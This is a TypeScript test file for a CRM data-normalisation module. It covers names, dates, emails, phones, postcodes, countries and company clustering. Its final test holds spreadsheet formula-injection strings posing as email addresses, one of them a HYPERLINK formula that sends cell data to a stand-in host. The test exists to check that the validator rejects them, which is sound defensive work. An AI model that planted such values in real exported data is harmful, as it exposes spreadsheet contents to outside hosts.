import { describe, expect, it } from "vitest";
import {
  canonicalCountry,
  canonicalizeName,
  hasCitationCruft,
  isCountry,
  isCurrencyText,
  isNameishColumn,
  isPhoneColumn,
  looksGarbled,
  looksLikePostcode,
  normalizePostcode,
  needsPhoneNormalize,
  normalizePhone,
  stripCitations,
  stripCurrency,
  clusterKey,
  fingerprint,
  isEmail,
  isNumberLike,
  needsNumberNormalize,
  normalizeNumber,
  parseDate,
  repairEmail,
  toTitleCase,
  trimValue,
} from "./normalize";

describe("trimValue", () => {
  it("trims ends and collapses internal runs", () => {
    expect(trimValue("  John   Smith ")).toBe("John Smith");
    expect(trimValue("ok")).toBe("ok");
  });
});

describe("toTitleCase", () => {
  it("keeps apostrophe names intact", () => {
    expect(toTitleCase("o'brien")).toBe("O'Brien");
    expect(toTitleCase("D'ANGELO")).toBe("D'Angelo");
  });
  it("normalises casing chaos", () => {
    expect(toTitleCase("JOHN smith")).toBe("John Smith");
    expect(toTitleCase("anne-marie")).toBe("Anne-Marie");
  });
  it("keeps common acronyms uppercase in job titles", () => {
    expect(toTitleCase("vp of sales")).toBe("VP of Sales");
    expect(toTitleCase("VP of Sales")).toBe("VP of Sales");
    expect(toTitleCase("cto")).toBe("CTO");
    expect(toTitleCase("ceo")).toBe("CEO");
    expect(toTitleCase("it manager")).toBe("IT Manager");
    expect(toTitleCase("head of hr")).toBe("Head of HR");
  });
  it("keeps all-caps legal suffixes uppercase, title-cases the rest", () => {
    expect(toTitleCase("sexton-owens llc")).toBe("Sexton-Owens LLC");
    expect(toTitleCase("globex plc")).toBe("Globex PLC");
    expect(toTitleCase("ACME INC")).toBe("Acme Inc");
    expect(toTitleCase("initech ltd")).toBe("Initech Ltd");
  });
  it("does not uppercase ordinary words", () => {
    expect(toTitleCase("director of marketing")).toBe("Director of Marketing");
    expect(toTitleCase("account executive")).toBe("Account Executive");
  });
});

describe("parseDate", () => {
  it("parses common formats to ISO", () => {
    expect(parseDate("09/03/2024", true)?.iso).toBe("2024-03-09");
    expect(parseDate("3 Mar 2024", true)?.iso).toBe("2024-03-03");
    expect(parseDate("2024-01-15", true)?.iso).toBe("2024-01-15");
  });
  it("rejects impossible calendar dates", () => {
    expect(parseDate("2024-02-30", true)).toBeNull();
    expect(parseDate("2024-13-01", true)).toBeNull();
    expect(parseDate("31/02/2024", true)).toBeNull();
  });
});

describe("isEmail", () => {
  it("accepts valid and rejects junk", () => {
    expect(isEmail("a@b.com")).toBe(true);
    expect(isEmail("a.hall@zoom.us")).toBe(true);
    expect(isEmail("tomh@a...")).toBe(false);
    expect(isEmail("x@y")).toBe(false);
    expect(isEmail("plainstring")).toBe(false);
  });
});

describe("repairEmail", () => {
  it("repairs mechanical typos into valid addresses", () => {
    expect(repairEmail("sarah@@outlook.com")).toBe("sarah@outlook.com");
    expect(repairEmail("fatimag AT intercom.com")).toBe("fatimag@intercom.com");
    expect(repairEmail("mike @ gmail.com")).toBe("mike@gmail.com");
    expect(repairEmail("hannah@twilio,com")).toBe("hannah@twilio.com");
  });
  it("leaves unrepairable junk invalid", () => {
    expect(isEmail(repairEmail("kowals..."))).toBe(false);
    expect(isEmail(repairEmail("none"))).toBe(false);
  });
});

describe("canonicalCountry", () => {
  it("maps aliases to a canonical name", () => {
    expect(canonicalCountry("US")).toBe("United States");
    expect(canonicalCountry("u.s.a.")).toBe("United States");
    expect(canonicalCountry("uk")).toBe("United Kingdom");
    expect(canonicalCountry("Deutschland")).toBe("Germany");
  });
  it("returns null for unknown values", () => {
    expect(canonicalCountry("Atlantis")).toBeNull();
  });
});

describe("fingerprint", () => {
  it("collapses punctuation, case and word order", () => {
    expect(fingerprint("Acme, Inc.")).toBe("acme inc");
    expect(fingerprint("INC  Acme")).toBe("acme inc");
    expect(fingerprint("ACME INC")).toBe("acme inc");
  });
});

describe("canonicalizeName", () => {
  it("maps the first-name nickname, leaves the surname", () => {
    expect(canonicalizeName("Bob Smith")).toBe("Robert Smith");
    expect(canonicalizeName("Mike Jones")).toBe("Michael Jones");
    expect(canonicalizeName("Liz")).toBe("Elizabeth");
  });
  it("leaves formal and unknown names untouched", () => {
    expect(canonicalizeName("Robert Smith")).toBe("Robert Smith");
    expect(canonicalizeName("Jack Brown")).toBe("Jack Brown"); // ambiguous, left alone
    expect(canonicalizeName("Aisha Khan")).toBe("Aisha Khan");
  });
});

describe("money as text", () => {
  it("detects currency text and strips to a number", () => {
    expect(isCurrencyText("$780,000,000")).toBe(true);
    expect(isCurrencyText("£1,234.56")).toBe(true);
    expect(isCurrencyText("780")).toBe(false);
    expect(stripCurrency("$780,000,000")).toBe("780000000");
    expect(stripCurrency("£1,234.56")).toBe("1234.56");
  });
});

describe("citation / footnote cruft", () => {
  it("detects and strips brackets and daggers", () => {
    expect(hasCitationCruft("The Eras Tour †")).toBe(true);
    expect(hasCitationCruft("plain")).toBe(false);
    expect(stripCitations("1[4]")).toBe("1");
    expect(stripCitations("The Eras Tour †")).toBe("The Eras Tour");
    expect(stripCitations("$229,100,000[b]")).toBe("$229,100,000");
  });
});

describe("phone normalization", () => {
  it("normalizes mixed CRM phone formats to a consistent shape", () => {
    expect(normalizePhone("+1-268-822-6332x26814")).toBe("+12688226332 ext. 26814");
    expect(normalizePhone("(522)382-8559")).toBe("5223828559");
    expect(normalizePhone("449.977.1729x282")).toBe("4499771729 ext. 282");
    expect(normalizePhone("+1-894-933-6997")).toBe("+18949336997");
  });
  it("is idempotent and rejects non-phones", () => {
    const once = normalizePhone("(522)382-8559");
    expect(normalizePhone(once)).toBe(once);
    expect(normalizePhone("not a phone")).toBe("");
    expect(normalizePhone("123")).toBe(""); // too few digits
    expect(needsPhoneNormalize("5223828559")).toBe(false);
    expect(needsPhoneNormalize("(522)382-8559")).toBe(true);
  });
  it("detects a phone column but not a date column", () => {
    expect(isPhoneColumn(["(522)382-8559", "449.977.1729", "864-894-1347", "1974876994"])).toBe(true);
    expect(isPhoneColumn(["Alice", "Bob", "Carol"])).toBe(false);
  });
});

describe("country + postcode typing", () => {
  it("recognises countries (aliases and canonical names)", () => {
    expect(isCountry("United States")).toBe(true);
    expect(isCountry("Micronesia")).toBe(true);
    expect(isCountry("us")).toBe(true);
    expect(isCountry("Atlantis")).toBe(false);
  });
  it("recognises and normalises postcodes", () => {
    expect(looksLikePostcode("90210")).toBe(true);
    expect(looksLikePostcode("ec1a 1bb")).toBe(true);
    expect(normalizePostcode("ec1a1bb")).toBe("EC1A 1BB");
    expect(normalizePostcode("90210")).toBe("90210");
    expect(normalizePostcode("hello")).toBe("");
  });
});

describe("citation strip does not destroy bracketed data", () => {
  it("strips real citation refs but leaves list/array brackets alone", () => {
    expect(stripCitations("1[4]")).toBe("1");
    expect(stripCitations("The Eras Tour †")).toBe("The Eras Tour");
    expect(stripCitations("$229,100,000[b]")).toBe("$229,100,000");
    // category arrays must be untouched, never emptied
    expect(stripCitations("[KADIN]")).toBe("[KADIN]");
    expect(stripCitations("[ERKEK, COCUK, KADIN, AKTIFSPOR]")).toBe("[ERKEK, COCUK, KADIN, AKTIFSPOR]");
    expect(hasCitationCruft("[KADIN]")).toBe(false);
    expect(hasCitationCruft("[ERKEK, COCUK, KADIN]")).toBe(false);
    expect(hasCitationCruft("1[4]")).toBe(true);
  });
});

describe("postcode leading zeros + clusterKey order", () => {
  it("restores dropped leading zeros on ZIPs", () => {
    expect(normalizePostcode("9539")).toBe("09539");
    expect(normalizePostcode("6600")).toBe("06600");
    expect(looksLikePostcode("9539")).toBe(true);
    expect(normalizePostcode("49618")).toBe("49618");
  });
  it("clusterKey unifies punctuation/case but preserves word order", () => {
    expect(clusterKey("Acme, Inc.")).toBe(clusterKey("ACME INC"));
    expect(clusterKey("Sexton-Owens")).not.toBe(clusterKey("Owens-Sexton"));
  });
  it("clusterKey folds common company legal forms", () => {
    expect(clusterKey("Globex Corp")).toBe(clusterKey("Globex Corporation"));
    expect(clusterKey("Acme Inc")).toBe(clusterKey("Acme Incorporated"));
    expect(clusterKey("Initech Ltd")).toBe(clusterKey("Initech Limited"));
    // must NOT merge genuinely different entities
    expect(clusterKey("Sexton-Owens LLC")).not.toBe(clusterKey("Owens-Sexton LLC"));
    // a bare legal word is not merged into its long form
    expect(clusterKey("Corp")).not.toBe(clusterKey("Corporation"));
  });
});

describe("garbled text detection", () => {
  it("flags doubled-character and digit-in-name corruption only", () => {
    expect(looksGarbled("KKeevvin")).toBe(true);
    expect(looksGarbled("JJoonnes")).toBe(true);
    expect(looksGarbled("Tho8mas")).toBe(true);
    expect(looksGarbled("Smith")).toBe(false);
    expect(looksGarbled("Aaron")).toBe(false); // single double is fine
    expect(looksGarbled("O'Brien")).toBe(false);
    expect(looksGarbled("Jos\u0007e")).toBe(true); // control char
    expect(looksGarbled("Jos\uFFFDe")).toBe(true); // replacement char (mojibake)
  });
  it("scopes to name-ish columns, not UUIDs or addresses", () => {
    expect(isNameishColumn(["Maria", "Kevin", "Smith", "Jones"])).toBe(true);
    expect(isNameishColumn(["56f3a452-b3f5-488b", "cd83e240-0d50"])).toBe(false);
    expect(isNameishColumn(["107 Joseph Station", "3577 Anita Knoll"])).toBe(false);
  });
});

describe("number formatting", () => {
  it("detects and strips thousands separators", () => {
    expect(isNumberLike("1,000")).toBe(true);
    expect(needsNumberNormalize("1,000")).toBe(true);
    expect(needsNumberNormalize("1000")).toBe(false);
    expect(normalizeNumber("1,250.50")).toBe("1250.50");
  });
});

describe("isEmail refuses formulas", () => {
  it("an address that a spreadsheet would run is not an address", () => {
    for (const v of ['=HYPERLINK("http://x?"&A1)@x.com', "+carol@example.com", "-a@example.com", "@a@example.com", "a(b)@example.com"]) {
      expect(isEmail(v), v).toBe(false);
    }
    expect(isEmail("carol+news@example.com")).toBe(true);
  });
});
